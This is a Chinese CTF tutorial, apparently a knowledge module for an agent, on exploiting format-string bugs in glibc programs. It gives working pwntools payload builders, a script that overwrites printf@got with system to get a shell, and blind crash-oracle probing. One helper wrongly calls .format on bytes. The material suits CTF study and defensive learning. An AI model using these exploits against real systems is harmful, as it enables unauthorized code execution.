---
title: CTF Pwn - 格式化字符串漏洞利用（Format String）
categories: ["pwn"]
topics:
  - format string
  - fmtstr
  - arbitrary read
  - arbitrary write
  - GOT overwrite
  - printf
signals:
  - printf(buf)
  - fprintf
  - sprintf
  - "%p"
  - "%n"
  - fmtstr
  - 格式化字符串
load_when: 用户输入被直接当作 printf/fprintf/sprintf/dprintf 的格式串，需要用任意读/任意写原语泄露 canary、PIE、libc 或栈地址，或覆写 GOT、返回地址与 libc 钩子。
---

# CTF Pwn - 格式化字符串漏洞利用（Format String）

> **适用版本**: glibc 2.27–2.42, pwntools 4.x, gdb + pwndbg
> **最后更新**: 2026-11-28
> **覆盖**: 任意读/任意写、参数偏移定位、分字节写、GOT 与返回地址覆写、盲打、参数不在栈上、长度与过滤绕过
> **参考**: ctf-wiki fmtstr 系列, pwntools pwnlib.fmtstr, ir0nstone notes, man7 printf(3)

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [printf 家族的格式语法](#printf-家族的格式语法)
  - [参数位置与栈偏移](#参数位置与栈偏移)
  - [任意读原语](#任意读原语)
  - [任意写原语与分字节写](#任意写原语与分字节写)
  - [GOT 与返回地址覆写](#got-与返回地址覆写)
  - [盲格式化与参数定位](#盲格式化与参数定位)
  - [参数不在栈上的情形](#参数不在栈上的情形)
  - [字符数控制与过滤绕过](#字符数控制与过滤绕过)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：确认漏洞与保护](#step-1确认漏洞与保护)
  - [Step 2：定位参数偏移](#step-2定位参数偏移)
  - [Step 3：建立读原语](#step-3建立读原语)
  - [Step 4：选择写目标](#step-4选择写目标)
  - [Step 5：构造写 payload](#step-5构造写-payload)
  - [Step 6：验证与远程](#step-6验证与远程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

判据只有一条：格式串来自用户输入，且调用时没有补齐参数。`printf(buf)`、`fprintf(fp, buf)`、`sprintf(dst, buf)`、`dprintf(fd, buf)`、`syslog(pri, buf)`、`err`/`warn`、`setproctitle(buf)` 都算。看到 `printf("%s", buf)` 说明写法正确，别在这条路上浪费时间。

五分钟内做完：

1. `checksec`：RELRO 决定 GOT 能否写；PIE 决定是否要先泄露代码地址；Canary 决定能否用 `%p` 顺手带走。
2. 数输出点：有回显先扫 `%p`；无回显只能盲打，见[盲格式化与参数定位](#盲格式化与参数定位)。
3. 数输入点：单次还是循环、缓冲区多大、有没有 `strcpy` 截断（地址里的 `\x00` 会被吃掉）。
4. 找可控指针：某个栈槽是否已指向 buffer，这决定能否把 payload 压到 40 字节内。
5. 定目标：Partial/No RELRO 打 GOT；Full RELRO 打返回地址或 libc 内部结构。

| 观察到的情况 | 优先路线 |
|--------------|----------|
| 有回显 + Partial/No RELRO | `%n` 把 `printf@got` 改成 `system`，下次输出直接是 shell |
| 有回显 + Full RELRO | `%p` 泄露栈/PIE，再 `%n` 写返回地址或 `__exit_funcs` |
| 长度极小或 `%n` 被禁 | 只做读：拿 canary、libc、PIE，转 ROP |
| 无回显但崩溃可观测 | 以"写对则存活"为 oracle 逐字节盲写 |
| 格式串在 argv 或全局区 | 先确认参数槽里有没有现成指针，见[参数不在栈上的情形](#参数不在栈上的情形) |
| 只调一次 printf 就退出 | 打 `__exit_funcs`/`.fini_array`，或改 GOT 后触发其它输出点 |

## 核心知识点

### printf 家族的格式语法

```text
%[parameter][flags][width][.precision][length]type
```

- `parameter`：`n$`，直接取第 n 个可变参数；不写则按顺序消费。
- `width`：最小输出宽度，`%100c` 输出 100 字节——这是推动 `%n` 计数器的唯一手段。
- `precision`：`%.5s` 最多取 5 字节；`%.100d` 用零补齐。
- `length`：`hh`(1B)、`h`(2B)、`l`(x64 下 8B)、`ll`(8B)。
- `type`：`d i u x X o c s p n %`。

三条关键性质：

1. 参数个数完全由格式串决定，与真实传参无关；缺参数时按 ABI 继续从寄存器保存区和栈上取值。
2. `%n` 把"已输出字节数"写进对应指针参数，长度由 `length` 决定：`%hhn` 1 字节、`%hn` 2 字节、`%n` 4 字节、`%ln` 8 字节。
3. 计数器单调递增，写入值按 256/65536/2³² 取模，因此分字节写必须按目标值升序排。

### 参数位置与栈偏移

x86-64（System V）调用 `printf(buf)` 时的参数槽：

```text
rdi = 格式串指针          ← 不参与 %N$ 编号
rsi = %1$   rdx = %2$   rcx = %3$   r8 = %4$   r9 = %5$
[rsp+8]  = %6$            ← 第一个栈上参数
[rsp+16] = %7$  ...
```

`call printf` 会把返回地址压栈，所以 `printf` 入口的 `rsp+8` 就是调用者的 `rsp`。调用者若把 `char buf[0x100]` 放在栈顶，从 `%6$p` 起读到的就是 `buf` 的内容——这就是"输入出现在第 6 个参数"的由来，并非固定规则。

x86（cdecl）：参数全在栈上，格式串在 `[esp]`，`%1$` 对应 `[esp+4]`，通常 1–8 内就能看到输入。

偏移必须实测，它随调用深度、局部变量布局、编译选项变化：

```python
io.sendline(b'AAAAAAAA' + b'.%p' * 30)
for i, v in enumerate(io.recvline().split(b'.')[1:], 1):
    if b'41414141' in v:
        print('offset =', i)
```

pwndbg 更快：在 `printf` 断点停下后 `fmtarg <栈地址>` 直接给出参数下标。若调用是 `printf(buf, x)`，真实参数占掉 `%1$`，后续下标整体后移。

### 任意读原语

- `%p` 读栈与寄存器：拿 canary（`%p` 按整数打印，不被 `\x00` 截断，最稳）、PIE 返回地址、libc 地址、栈地址。
- `%s` 解引用：把槽位里的值当地址读字符串，可读 GOT 中的 libc 指针。
- 组合：先 `%p` 拿到栈地址，算出目标地址，再用附加指针的 `%N$s` 读任意地址。

```python
def fmt_read(addr, offset, ptr=8):
    idx = offset
    for _ in range(4):                  # 下标位数会影响对齐，迭代收敛
        body = b'%' + str(idx).encode() + b'$s'
        body += b'A' * ((-len(body)) % ptr)
        if offset + len(body) // ptr == idx:
            break
        idx = offset + len(body) // ptr
    return body + (p64(addr) if ptr == 8 else p32(addr))
```

读取时用唯一分隔符（如 `b'\x7fEND'`）或固定长度收；泄露内容可能含任意字节，libc 地址高两字节为 `\x00`，读到 6 字节就够。`%s` 碰到不可读地址直接 `SIGSEGV`，盲试先用 `0x400000` 这类必然可读的地址校准。

### 任意写原语与分字节写

思路：输出足够字符把计数器推到目标值，再用 `%hhn` 写一字节。单字节例子（把 `0x3b` 写到 `0x404050`）：

```python
payload  = b'%59c%8$hhn'          # 59 字节输出 → 计数 0x3b
payload += b'A' * ((-len(payload)) % 8)
payload += p64(0x404050)          # 指针落在 %8$ 对应的槽位
```

`8` 不是猜的：指针在 buffer 内偏移除以 8，再加基址下标。手写最容易错的就是这个换算，用下面这个通用函数：

```python
def fmt_write(writes, offset, numbwritten=0, ptr=8):
    """writes: {addr: bytes}；offset 为首个可控参数下标。"""
    atoms = sorted((b, addr + i)
                   for addr, data in writes.items()
                   for i, b in enumerate(data))
    idx = offset
    for _ in range(4):
        body, cur = b'', numbwritten
        for j, (val, _) in enumerate(atoms):
            pad = (val - cur) % 256
            if pad:
                body += b'%%%dc' % pad
            body += b'%%%d$hhn' % (idx + j)
            cur = val
        padlen = (-len(body)) % ptr
        base = offset + (len(body) + padlen) // ptr
        if base == idx:
            break
        idx = base
    body += b'A' * padlen
    pack = p64 if ptr == 8 else p32
    return body + b''.join(pack(a) for _, a in atoms)
```

要点：

- `atoms` 按目标字节升序，计数器只增不回绕，总输出 ≤ 255×字节数。
- 地址附加在末尾：`p64` 里的 `\x00` 只终止输出，不影响栈上槽位内容，写入已经发生。
- 写 6 字节约 1.5KB 输出，不会触发超时；写 8 字节则要覆盖 `0x0000` 高位，必须补满 65536，得不偿失。
- 换成 `%hn`/`%n` 只需把模数改成 65536/2³²，写入次数变少但输出量暴涨，远程慎用。

### GOT 与返回地址覆写

GOT 路线：

- 覆写只在下一次调用时生效：把 `printf@got` 改成 `system`，程序下次 `printf(用户输入)` 就成了 `system(用户输入)`。
- 常用入口：`printf`（必然再调用）、`atoi`/`strtol`（读菜单）、`free`（参数是堆指针，需先放入 `/bin/sh`）、`strlen`、`__stack_chk_fail`（改成 `main` 或 win，绕过 canary）。
- 只写低 2–3 字节：同一 libc 内两函数高位字节相同、页内低 12 bit 固定。`printf` 与 `system` 通常不在同一 64KB 区间，写 3 字节（`%hhn` + `%hn`）最稳。
- Full RELRO 下 GOT 只读，`%n` 直接段错误，不要浪费一次交互。

返回地址路线：

- 先要有栈地址：`%p` 泄露 `0x7fff...` 附近的值，按栈帧偏移算到 saved rip。
- 常见做法是覆盖低 2 字节跳到同页的 `win`/gadget，PIE 也适用（页内偏移不变）。
- 从代码地址改成 libc 地址要写满 6 字节（`0x55...` → `0x7f...`），输出量大且易错；能写 GOT 就别写返回地址。

Full RELRO 的替代目标：

| 目标 | 适用版本 | 说明 |
|------|----------|------|
| `__exit_funcs` | glibc < 2.34 较容易 | `exit` 时遍历，需处理 PTR_MANGLE 或改写已有项 |
| `_IO_2_1_stdout_` / `_IO_list_all` | 全版本 | FSOP，需过 vtable 校验（≥2.24 限定在 `__libc_IO_vtables`） |
| `__free_hook` / `__malloc_hook` | glibc < 2.34 | 2.34 起已移除 |
| `tls_dtor_list` | glibc ≥ 2.34 | 需先泄露 pointer guard |
| `.fini_array` | 静态链接 / Partial RELRO | 程序退出时调用 |

### 盲格式化与参数定位

两种"盲"：

1. 有回显、无二进制：直接扫 `%p`，找出现 `0x41414141...` 的下标，再用泄露的栈值推地址。
2. 无回显：只能把"进程存活/崩溃"当 oracle，靠写入副作用探测下标。

```python
for k in range(1, 41):
    io = process('./chall')
    payload = b'%' + str(k).encode() + b'$hhn'
    payload += b'A' * ((-len(payload)) % 8) + p64(0x404050)   # 已知可写地址
    io.sendline(payload)
    alive = io.poll() is None
    io.close()
    if alive:
        print('hit', k)
```

命中时 `%hhn` 写到可写地址，进程继续；不命中时把栈上的随机值当地址，大概率崩溃。随机值偶尔也可写，需换几个目标地址交叉确认。

盲写注意：

- 无法确认写入值，目标要选"部分正确就够"的，例如返回地址低 1–2 字节。
- fork 型服务每次连接都是新进程，崩溃可无限重试。
- 无回显不等于没有输出，可能只是 `fprintf` 写到文件或 `dprintf` 写到别的 fd；先确认程序把结果写去哪，再决定能否拿到交互。

### 参数不在栈上的情形

- `fprintf(fp, buf)` / `dprintf(fd, buf)`：参数寄存器布局与 `printf` 相同，`%1$` 仍是 `rsi`；区别只在输出目标，若 fp/fd 不是我们的连接，就退化成盲打。
- `sprintf(dst, buf)` / `snprintf`：结果写进 `dst`，可以用 `%n` 写 `dst` 之后的内存，也可以故意写爆 `dst`；看不到回显但副作用仍在。
- `syslog`、`err`、`warn`：输出到 stderr 或 syslog，常被用来隐藏回显。
- 格式串来自 `argv[1]`（`printf(argv[1])`）：字符串在进程初始栈的高地址，不在 `printf` 参数区，附加的地址**不会**出现在任何 `%N$` 槽位。可行路线：
  1. 若调用是 `printf(argv[1], buf)`，`buf` 指针在 `%1$`，直接 `%1$hhn` 写它指向的内存。
  2. 只做读：`%1$s` 读 `buf`，或 `%p` 泄露栈/代码地址后转 ROP。
  3. 找栈上现成的、指向可控缓冲区的指针槽位，用它当地址参数，无需附加地址。
  4. 若程序随后把 argv 复制进局部 buffer 再 `printf`，就回到常规情形。
- 格式串在全局 `.bss`（如 `char fmt[0x100]`）：地址已知或可泄露，附加地址法可用，但要确认拷贝函数没有因 `\x00` 截断。
- wrapper（`void logmsg(char *m){ printf(m); }`）：偏移整体后移，必须在真实调用点测。

### 字符数控制与过滤绕过

- 长度上限：优先 `%hhn` 少写字节；只覆写低 1–2 字节；复用栈上已有指针可把 payload 压到 40 字节以内。
- 输出量：`%hhn` 级联总量 ≤ 255×n；`%hn` 最坏 65535×n，远程易超时，非必要不用。
- 禁用 `%n`：`_FORTIFY_SOURCE` 下，含 `%n` 且格式串位于可写段时 glibc 直接 `*** %n in writable segment detected ***` 并 abort，此时只能读不能写。
- 过滤 `\n`/空格/`\x00`：用 `send` 而非 `sendline`；地址里的 `\x00` 只能放末尾，被 `strcpy` 截断时改用已有指针。
- 限制 `%` 个数或输入长度：把写操作拆到多轮循环里，每轮写 2 字节。
- 过滤 `$`：用 pwntools 的 `no_dollars=True` 生成顺序参数写法，或手工用 `%c` 逐个消耗参数。
- 输出被缓冲：`printf` 在 socket 上常是全缓冲，可加大一次输出或等程序 `exit` 时 flush。

## 攻击链与解题流程

### Step 1：确认漏洞与保护

```bash
file ./chall; checksec --file=./chall
readelf -r ./chall | grep -E "printf|atoi|free|strlen"
objdump -d ./chall | grep -A30 "<main>:" | head -60
strings -a ./chall | grep -iE "%p|%s|flag|/bin/sh"
```

确认 RELRO 等级、PIE、以及 `printf` 调用点是否带了真实参数。

### Step 2：定位参数偏移

发送 `AAAAAAAA` 加 30 个 `%p`，找 `41414141` 的下标；或直接用 pwndbg `fmtarg`。若输入前面还有提示文字被同一个 `printf` 输出，把这段字节数记进 `numbwritten`。

### Step 3：建立读原语

```python
io.sendlineafter(b'> ', b'%7$p.%9$p.%11$p')
vals = io.recvline().split(b'.')
leak = int(vals[0], 16)
```

优先拿三样：栈地址（算返回地址）、代码地址（破 PIE）、libc 地址（读 GOT 或找 `__libc_start_main+243`）。canary 用 `%p` 直接取，别用 `%s`（首字节是 `\x00`，会被截断）。

### Step 4：选择写目标

按 Step 1 的保护定：可写 GOT 就 `printf@got`/`atoi@got` → `system`；Full RELRO 就返回地址、`__exit_funcs` 或 FSOP。目标地址必须可写，写只读页只会换来一次崩溃。

### Step 5：构造写 payload

```python
from pwn import *
context.binary = elf = ELF('./chall')
libc = ELF('./libc.so.6')
io = process('./chall')

io.sendline(fmt_read(elf.got['printf'], 6))          # %7$s 读 GOT
libc.address = u64(io.recv(6).ljust(8, b'\x00')) - libc.sym['printf']

payload = fmt_write({elf.got['printf']: p64(libc.sym['system'])[:3]}, offset=6)
io.sendlineafter(b'> ', payload)
io.sendline(b'/bin/sh')
io.interactive()
```

先用 pwntools 的 `fmtstr_payload(6, {elf.got['printf']: p64(libc.sym['system'])[:3]})` 对照，两者生成结果应等价；不等价时优先信手写版并检查对齐。

### Step 6：验证与远程

本地 `process` → 同 libc 的本地 loader（`patchelf` 或 `LD_PRELOAD`）→ 远程。每步保留交互日志；失败先看是偏移错、对齐错还是写到只读页，别急着重跑。

## 常见变体与绕过

- **一次成型 payload**：栈槽里已有指向 buffer 的指针时，`%N$hhn` 不需要附加地址，payload 可缩到 40 字节内，专治长度限制。
- **多轮写**：程序循环读时每轮只写 1–2 字节，绕开总长度限制，也分散了输出量。
- **`%n` 被禁**：只做信息泄露，拿 canary/libc/PIE 后走栈溢出，见 `knowledge/pwn-stack-rop.md`。
- **Full RELRO**：转 `__exit_funcs`、`_IO_2_1_stdout_`（FSOP）或 glibc < 2.34 的 `__free_hook`；堆侧细节见 `knowledge/pwn-heap-glibc.md`。
- **静态链接**：没有可写 GOT，改打 `.fini_array`、`__exit_funcs` 或返回地址。
- **无回显**：oracle 盲打；若服务 fork，崩溃无成本，可爆破 1 字节返回地址（256 次）。
- **argv/全局缓冲区**：附加地址可能进不了参数槽，改用已有指针或只做读。
- **seccomp**：写 GOT 后不能 `execve`，改成 ORW 链，见 `knowledge/pwn-shellcode-seccomp.md`。
- **32 位差异**：指针 4 字节、`%n` 写 4 字节，常用 `%hn` 两次；libc 基址随机化只有 8–12 bit，可爆破。
- **AArch64**：`x0` 是格式串，`x1`–`x7` 对应 `%1$`–`%7$`，之后才是栈；`%n` 语义不变。

## 工具与脚本模板

```bash
checksec --file=./chall
readelf -r ./chall | grep -E "printf|atoi|free"
objdump -R ./chall | head -20
ROPgadget --binary ./chall --only "pop|ret" | head
```

pwndbg：`b printf` → `fmtarg 0x7fffffffe000`；`telescope $rsp 20` 看参数槽；`vmmap` 确认目标页可写。

```python
from pwn import *
context.binary = elf = ELF('./chall')
context.log_level = 'debug'

# 1. 自动找偏移并生成写入（offset 未知时）
def exec_fmt(payload):
    p = process('./chall')
    p.sendline(payload)
    return p.recvall(timeout=2)

autofmt = FmtStr(exec_fmt)
print('offset =', autofmt.offset)

# 2. 已知偏移时直接生成
payload = fmtstr_payload(autofmt.offset, {elf.got['printf']: p64(0xdeadbeef)[:3]})

# 3. 只读原语 / 泄露
io = process('./chall')
io.sendline(fmt_read(elf.got['printf'], 6))
leak = u64(io.recv(6).ljust(8, b'\x00'))
```

手工定位偏移的交互骨架：

```python
def probe(i):
    io.sendlineafter(b'> ', b'%{}$p'.format(i).encode())
    return io.recvline().strip()
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| 偏移总差一位 | `%1$` 是第一个可变参数，不是格式串本身 | x64 从 `rsi` 数起，用实测覆盖假设 |
| 写入值差 1 | 漏算提示文字或 `\n` 的字节数 | 把 `numbwritten` 显式传进生成函数 |
| `%s` 处崩溃 | 槽位值不是合法指针 | 先用可读地址校准，再换下标 |
| 写入后毫无反应 | 目标在只读页（Full RELRO）或改的是副本 | `vmmap`/`readelf -l` 确认权限，换目标 |
| 跳转地址错 2 字节 | 只写 2 字节但两符号不在同一 64KB 区间 | 改 3 字节（`%hhn` + `%hn`） |
| payload 太长 | 写了 8 字节或未排序 | 只写需要的 2–3 字节，按值升序 |
| `%n` 直接 abort | FORTIFY 检测到可写段格式串 | 放弃写，转信息泄露 |
| 远程卡住无输出 | 全缓冲，或 payload 被截断 | 加一次大输出触发 flush；检查长度与 `\x00` |
| 本地通远程崩 | libc 版本不同 | 用题目 libc + 对应 loader 复现 |

验证顺序：`fmt_write` 生成的 payload 先喂本地，在 `printf` 返回处看目标内存是否变成期望值；再比 `fmtstr_payload` 的结果；最后远程。三步都对不上时，先怀疑偏移与对齐，再怀疑目标地址。

## 进阶方向

- 一次成型/短 payload 技巧：复用已有指针，把写入次数压到最少。
- FSOP 与 `__exit_funcs`：`_IO_2_1_stdout_`、`_IO_list_all`、vtable 校验绕过。
- 与堆结合：用 `%n` 改 tcache fd 或 `_IO_FILE` 字段，见 `knowledge/pwn-heap-glibc.md`。
- 与 ROP 结合：`%s` 泄露 canary 后回栈溢出，见 `knowledge/pwn-stack-rop.md`。
- 多架构：AArch64/ARM 的参数寄存器与栈布局差异。
- 自动化：把偏移探测、目标选择、写入校验串成一个脚本，减少手工失误。

## 参考来源

- [ctf-wiki 格式化字符串原理介绍](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/fmtstr-intro/) — 访问于 2026-11-28
- [ctf-wiki 格式化字符串利用](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/fmtstr-exploit/) — 访问于 2026-11-28
- [ctf-wiki 格式化字符串例子](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/fmtstr-example/) — 访问于 2026-11-28
- [pwntools pwnlib.fmtstr](https://docs.pwntools.com/en/stable/fmtstr.html) — 访问于 2026-11-28
- [ir0nstone notes: Format String](https://ir0nstone.gitbook.io/notes/binexp/stack/format-string) — 访问于 2026-11-28
- [man7 printf(3)](https://man7.org/linux/man-pages/man3/printf.3.html) — 访问于 2026-11-28
- [GNU C Library: Formatted Output](https://www.gnu.org/software/libc/manual/html_node/Formatted-Output.html) — 访问于 2026-11-28
- [Wikipedia: Uncontrolled format string](https://en.wikipedia.org/wiki/Uncontrolled_format_string) — 访问于 2026-11-28
